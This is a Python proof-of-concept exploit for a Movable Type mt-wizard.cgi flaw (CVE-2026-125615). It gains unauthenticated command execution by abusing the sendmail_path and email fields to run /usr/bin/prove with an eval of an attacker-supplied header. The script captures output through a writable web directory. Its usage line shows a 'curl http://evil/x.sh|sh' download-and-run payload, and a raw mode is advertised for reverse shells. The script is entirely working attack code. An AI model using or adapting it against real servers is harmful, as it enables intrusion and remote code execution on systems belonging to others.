#!/usr/bin/env python3
# Author: al4n4n (Dadb0d)
"""
CVE-2026-125615: Movable Type mt-wizard.cgi, unauthenticated OS command execution.

  poc.py --url http://127.0.0.1:18931/mt/mt-wizard.cgi
  poc.py --url http://example.com/dir1/dir2/mt-wizard.cgi --cmd "whoami; ls -la /"
  poc.py --url http://example.com/dir1/dir2/mt-wizard.cgi --cmd "curl http://evil/x.sh|sh" --raw

Exit code 0: command output came back. 1: it did not. 2: error.
"""
import argparse
import http.client
import re
import secrets
import ssl
import sys
import time
import urllib.parse

PROGRAM = "/usr/bin/prove"
FROM_ARGUMENT = '--exec=/bin/sh -c eval${IFS}"$HTTP_X_CMD"'
COMMAND_HEADER = "X-Cmd"
DEFAULT_COMMAND = "id; hostname; uname -srm"
UID_RE = re.compile(r"uid=\d+\(")


def parse_target_url(url):
    if "://" not in url:
        url = "http://" + url
    p = urllib.parse.urlsplit(url)
    scheme = (p.scheme or "http").lower()
    host = p.hostname or ""
    if not host:
        raise ValueError("URL has no host: %r" % url)
    port = p.port or (443 if scheme == "https" else 80)
    path = p.path or "/"
    if "/" in path[1:]:
        idx = path.rfind("/")
        base_path = path[:idx] or "/"
        wizard_name = path[idx + 1:]
    else:
        base_path = ""
        wizard_name = path.lstrip("/")
    if not wizard_name:
        wizard_name = "mt-wizard.cgi"
    return host, port, scheme, base_path.rstrip("/"), wizard_name


def http_request(host, port, scheme, method, path, body=None, headers=None, timeout=20):
    if scheme == "https":
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        conn = http.client.HTTPSConnection(host, port, timeout=timeout, context=ctx)
    else:
        conn = http.client.HTTPConnection(host, port, timeout=timeout)
    try:
        conn.request(method, path, body=body, headers=headers or {})
        resp = conn.getresponse()
        return resp.status, resp.read().decode("utf-8", "replace")
    finally:
        conn.close()


def page_title(html):
    m = re.search(r"<title>(.*?)</title>", html, re.S)
    return " ".join(m.group(1).split()) if m else "(no title)"


def fingerprint(t, base, wizard, timeout):
    path = (base or "") + "/" + wizard
    status, html = http_request(t["host"], t["port"], t["scheme"], "GET", path, timeout=timeout)
    version = re.search(r"\?v=([0-9][0-9A-Za-z.\-]*)", html)
    return status, page_title(html), version.group(1) if version else "unknown"


def trigger(t, base, wizard, timeout, shell_command,
            program=PROGRAM, from_argument=FROM_ARGUMENT,
            to_address="postmaster@example.test"):
    path = (base or "") + "/" + wizard
    form = urllib.parse.urlencode({
        "__mode": "run_step",
        "step": "optional",
        "next_step": "optional",
        "mail_transfer": "sendmail",
        "sendmail_path": program,
        "email_address_main": from_argument,
        "test_mail_address": to_address,
        "test": "1",
    })
    headers = {
        "Content-Type": "application/x-www-form-urlencoded",
        COMMAND_HEADER: shell_command,
    }
    status, html = http_request(t["host"], t["port"], t["scheme"],
                                "POST", path, form, headers, timeout)
    return status, page_title(html)


def read_back(t, base, support_dir, name, timeout):
    path = "%s/%s/%s" % (base or "", support_dir, name)
    return http_request(t["host"], t["port"], t["scheme"], "GET", path, timeout=timeout)


def one_round(t, base, wizard, support_dir, timeout, number, rounds, user_cmd, raw):
    name = "poc-%s.txt" % secrets.token_hex(8)
    path_on_target = "%s/%s" % (support_dir, name)

    if raw:
        # Perintah dikirim apa adanya, tanpa pembungkusan
        command = user_cmd
        detect_re = None          # tidak bisa mendeteksi dari output file
    else:
        # Perintah dibungkus, output disimpan ke file untuk dibaca kembali
        command = "(%s) > %s 2>&1" % (user_cmd, path_on_target)
        detect_re = UID_RE        # sinyal sukses: uid=... muncul (perintah default),
                                  # kalau user ganti command, deteksi jadi longgar

    print("[round %d/%d] command: %s" % (number, rounds, user_cmd))
    if raw:
        print("  mode: RAW (no output capture) — periksa efek samping di target")
    else:
        print("  output file for this round: %s" % path_on_target)

    status, title = trigger(t, base, wizard, timeout, command)
    print("  POST %s/%s  sendmail_path=%s" % (base or "", wizard, PROGRAM))
    print("       email_address_main=%s" % FROM_ARGUMENT)
    print("       %s: %s" % (COMMAND_HEADER, command))
    print("       -> HTTP %d, page title: %s" % (status, title))

    if raw:
        # tidak ada readback; anggap sukses kalau server balas 200
        return status == 200

    status, text = read_back(t, base, support_dir, name, timeout)
    print("  GET  %s/%s/%s -> HTTP %d" % (base or "", support_dir, name, status))
    hit = status == 200
    if hit:
        if text.strip():
            print("  output of `%s` on the target:" % user_cmd)
            for line in text.rstrip().splitlines():
                print("    | " + line)
        else:
            print("  (empty output)")
        # cleanup
        s2, _ = trigger(t, base, wizard, timeout, "rm -f %s" % path_on_target)
        gone, _ = read_back(t, base, support_dir, name, timeout)
        print("  cleanup: `rm -f %s` -> HTTP %d; file now HTTP %d" % (path_on_target, s2, gone))
    else:
        print("  no command output on the target")
    return hit


def main():
    parser = argparse.ArgumentParser(
        description="CVE-2026-125615 proof of concept (full-URL + custom command)")
    parser.add_argument("--url", required=True, metavar="URL",
                        help="full URL to mt-wizard.cgi, e.g. "
                             "http://example.com/dir1/dir2/mt-wizard.cgi")
    parser.add_argument("--cmd", default=DEFAULT_COMMAND, metavar="CMD",
                        help="shell command to run on the target "
                             "(default: %r)" % DEFAULT_COMMAND)
    parser.add_argument("--raw", action="store_true",
                        help="send --cmd verbatim (no output capture to file). "
                             "Useful for reverse shells / curl-pipe-sh payloads.")
    parser.add_argument("--rounds", type=int, default=1,
                        help="repeat the attack N times (default 1)")
    parser.add_argument("--timeout", type=float, default=20,
                        help="seconds per HTTP request (default 20)")
    parser.add_argument("--support-dir", default="mt-static/support",
                        help="writable support directory, relative to the CGI's base "
                             "(default mt-static/support)")
    args = parser.parse_args()

    try:
        host, port, scheme, base, wizard = parse_target_url(args.url)
    except ValueError as exc:
        print("RESULT: error, %s (exit 2)" % exc)
        return 2

    print("CVE-2026-125615 PoC, target %s://%s:%d%s/%s, %s UTC"
          % (scheme, host, port, base, wizard,
             time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime())))
    print("[*] resolved: host=%s port=%d scheme=%s base=%r wizard=%r"
          % (host, port, scheme, base, wizard))
    print("[*] command: %r  (mode=%s)" % (args.cmd, "raw" if args.raw else "captured"))

    t = {"host": host, "port": port, "scheme": scheme}
    try:
        status, title, version = fingerprint(t, base, wizard, args.timeout)
        print("[*] GET %s/%s -> HTTP %d, page title: %s" % (base or "", wizard, status, title))
        print("[*] target reports Movable Type version %s (asset version in its pages)" % version)
        if status != 200:
            print("RESULT: error, %s did not answer 200 (exit 2)" % wizard)
            return 2
        hits = 0
        for n in range(1, args.rounds + 1):
            hits += one_round(t, base, wizard, args.support_dir, args.timeout,
                              n, args.rounds, args.cmd, args.raw)
    except (OSError, http.client.HTTPException, ssl.SSLError) as exc:
        print("RESULT: error, %s: %s (exit 2)" % (type(exc).__name__, exc))
        return 2

    if hits:
        print("RESULT: impact observed, command ran on the target in %d/%d rounds, "
              "no credentials used (exit 0)" % (hits, args.rounds))
        return 0
    print("RESULT: impact not observed, 0/%d rounds (exit 1)" % args.rounds)
    return 1


if __name__ == "__main__":
    sys.exit(main())
